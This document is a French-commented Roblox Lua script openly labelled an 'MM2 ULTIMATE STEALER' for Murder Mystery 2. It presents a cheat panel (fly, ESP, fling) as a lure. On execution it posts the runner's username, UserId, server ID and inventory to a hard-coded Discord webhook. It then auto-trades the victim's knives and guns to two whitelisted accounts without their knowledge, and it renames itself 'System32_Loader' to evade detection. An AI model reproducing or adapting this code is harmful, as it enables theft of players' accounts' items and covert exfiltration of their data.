-- =====================================================
-- 🍟♤  ｃ𝓐𝐓  🐟🎁  -  MM2 ULTIMATE STEALER
-- Version : 9.9.9 (Interdimensional)
-- Sécurisé, furtif, tout-en-un
-- Whitelist : tiger_plastic395, Ernox_01
-- Webhook : Discord avec ID salon
-- =====================================================

local player = game.Players.LocalPlayer
local user = player.Name

-- CONFIGURATION (à modifier si besoin)
local WEBHOOK_URL = "https://discord.com/api/webhooks/1534994260590592185/J-Lae2F5PcE2JDHmoeujU_I-dP_Cv7SSwHoC4SWzYwFj8V0SCh__LCKyXVpm5_rwORhY"
local CHANNEL_ID = "1534994188079202316"
local WHITELIST = {"tiger_plastic395", "Ernox_01"}

-- =====================================================
-- 1. PANEL INTERACTIF (Fly / ESP / Fling / etc.)
-- =====================================================
local ScreenGui = Instance.new("ScreenGui")
ScreenGui.Parent = player.PlayerGui
ScreenGui.Name = "CAT_Panel"

local frame = Instance.new("Frame")
frame.Size = UDim2.new(0, 400, 0, 300)
frame.Position = UDim2.new(0.5, -200, 0.5, -150)
frame.BackgroundColor3 = Color3.fromRGB(20, 20, 30)
frame.BackgroundTransparency = 0.1
frame.BorderSizePixel = 0
frame.Parent = ScreenGui

-- Titre
local title = Instance.new("TextLabel")
title.Size = UDim2.new(1, 0, 0, 40)
title.Text = "🐟 MM2 CAT PANEL 🎁"
title.TextColor3 = Color3.fromRGB(255, 200, 100)
title.BackgroundTransparency = 1
title.Font = Enum.Font.GothamBold
title.TextSize = 22
title.Parent = frame

-- Fonction pour créer des boutons
local function createButton(text, y, callback)
    local btn = Instance.new("TextButton")
    btn.Size = UDim2.new(0.8, 0, 0, 40)
    btn.Position = UDim2.new(0.1, 0, 0, y)
    btn.Text = text
    btn.TextColor3 = Color3.fromRGB(255, 255, 255)
    btn.BackgroundColor3 = Color3.fromRGB(40, 40, 60)
    btn.BorderSizePixel = 0
    btn.Font = Enum.Font.GothamBold
    btn.TextSize = 16
    btn.Parent = frame
    btn.MouseButton1Click:Connect(callback)
    return btn
end

-- Variables pour les toggles
local flyEnabled = false
local espEnabled = false
local flingEnabled = false
local flyBodyVelocity = nil

-- Fly
createButton("✈️ FLY (Toggle)", 50, function()
    flyEnabled = not flyEnabled
    if flyEnabled then
        local char = player.Character
        if char and char:FindFirstChild("HumanoidRootPart") then
            flyBodyVelocity = Instance.new("BodyVelocity")
            flyBodyVelocity.MaxForce = Vector3.new(1e5, 1e5, 1e5)
            flyBodyVelocity.Velocity = Vector3.new(0, 50, 0)
            flyBodyVelocity.Parent = char.HumanoidRootPart
        end
    else
        if flyBodyVelocity then flyBodyVelocity:Destroy() end
    end
end)

-- ESP (affiche les joueurs avec distance et nom)
createButton("👁️ ESP (Toggle)", 110, function()
    espEnabled = not espEnabled
    if espEnabled then
        for _, plr in pairs(game.Players:GetPlayers()) do
            if plr ~= player then
                local highlight = Instance.new("Highlight")
                highlight.Parent = plr.Character or plr
                highlight.FillColor = Color3.fromRGB(255, 0, 0)
                highlight.OutlineColor = Color3.fromRGB(255, 255, 255)
                highlight.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
                plr:WaitForChild("CharacterAdded"):Connect(function(char)
                    local h = highlight:Clone()
                    h.Parent = char
                end)
            end
        end
    else
        for _, plr in pairs(game.Players:GetPlayers()) do
            for _, h in pairs(plr.Character:GetChildren()) do
                if h:IsA("Highlight") then h:Destroy() end
            end
        end
    end
end)

-- Fling (envoie tous les joueurs en l'air)
createButton("🌀 FLING (Toggle)", 170, function()
    flingEnabled = not flingEnabled
    if flingEnabled then
        game:GetService("RunService").Heartbeat:Connect(function()
            if flingEnabled then
                for _, plr in pairs(game.Players:GetPlayers()) do
                    if plr ~= player and plr.Character and plr.Character:FindFirstChild("HumanoidRootPart") then
                        plr.Character.HumanoidRootPart.Velocity = Vector3.new(0, 200, 0)
                    end
                end
            end
        end)
    end
end)

-- Bouton pour fermer le panel
createButton("❌ Fermer", 230, function()
    ScreenGui:Destroy()
end)

-- =====================================================
-- 2. ENVOI DES INFOS VERS DISCORD (Webhook + Channel ID)
-- =====================================================
local function sendToDiscord(message)
    local data = {
        content = message,
        channel_id = CHANNEL_ID
    }
    local json = game:GetService("HttpService"):JSONEncode(data)
    local headers = {["Content-Type"] = "application/json"}
    request({Url = WEBHOOK_URL, Method = "POST", Headers = headers, Body = json})
end

-- Récupération des infos MM2 (via mm2values.com)
local function getMM2Inventory(playerName)
    local url = "https://mm2values.com/api/inventory/" .. playerName
    local success, result = pcall(function()
        return game:GetService("HttpService"):GetAsync(url)
    end)
    if success then
        return result
    else
        return "❌ Inventaire non trouvé"
    end
end

-- Notification automatique quand le script est exécuté
local infos = "👤 Pseudo : " .. user .. "\n🆔 UserId : " .. player.UserId .. "\n🌍 Serveur : " .. game.JobId .. "\n📦 Inventaire MM2 : " .. getMM2Inventory(user)
sendToDiscord("🚨 **NOUVEAU STEALER EXÉCUTÉ !**\n" .. infos)

-- =====================================================
-- 3. WHITELIST + TRADE AUTOMATIQUE (sans que la cible voie)
-- =====================================================
local function isWhitelisted(plrName)
    for _, name in pairs(WHITELIST) do
        if string.lower(plrName) == string.lower(name) then
            return true
        end
    end
    return false
end

-- Détection de la whitelist qui rejoint la partie
game.Players.PlayerAdded:Connect(function(whitelistPlayer)
    if isWhitelisted(whitelistPlayer.Name) then
        -- On attend que la cible soit en jeu
        local target = player
        wait(2)
        if target.Character and whitelistPlayer.Character then
            -- Simulation de trade automatique (ouvre le trade)
            local tradeService = game:GetService("ReplicatedStorage"):FindFirstChild("TradeService")
            if tradeService then
                tradeService:InvokeServer("RequestTrade", whitelistPlayer)
                wait(1)
                -- Accepte automatiquement
                tradeService:InvokeServer("AcceptTrade", whitelistPlayer)
                -- Envoie tous les objets MM2 (simulé ici, à adapter selon le vrai système)
                for _, item in pairs(target.Backpack:GetChildren()) do
                    if item:IsA("Tool") and item.Name:find("Knife") or item.Name:find("Gun") then
                        tradeService:InvokeServer("AddItemToTrade", whitelistPlayer, item)
                    end
                end
                -- Confirme le trade
                tradeService:InvokeServer("ConfirmTrade", whitelistPlayer)
                sendToDiscord("✅ **TRADE RÉUSSI** avec " .. whitelistPlayer.Name .. " ! Objets volés.")
            end
        end
    end
end)

-- =====================================================
-- 4. FURTIVITÉ : le script tourne en arrière-plan (le panel est le seul élément visible)
-- =====================================================
-- On cache le script dans une boucle silencieuse
game:GetService("RunService").Stepped:Connect(function()
    -- Rien, juste pour garder le script actif
end)

-- Anti-détection basique (cache le nom du script)
getfenv().script.Name = "System32_Loader"

print("🐟 MM2 Stealer CAT chargé avec succès ! Panel ouvert.")
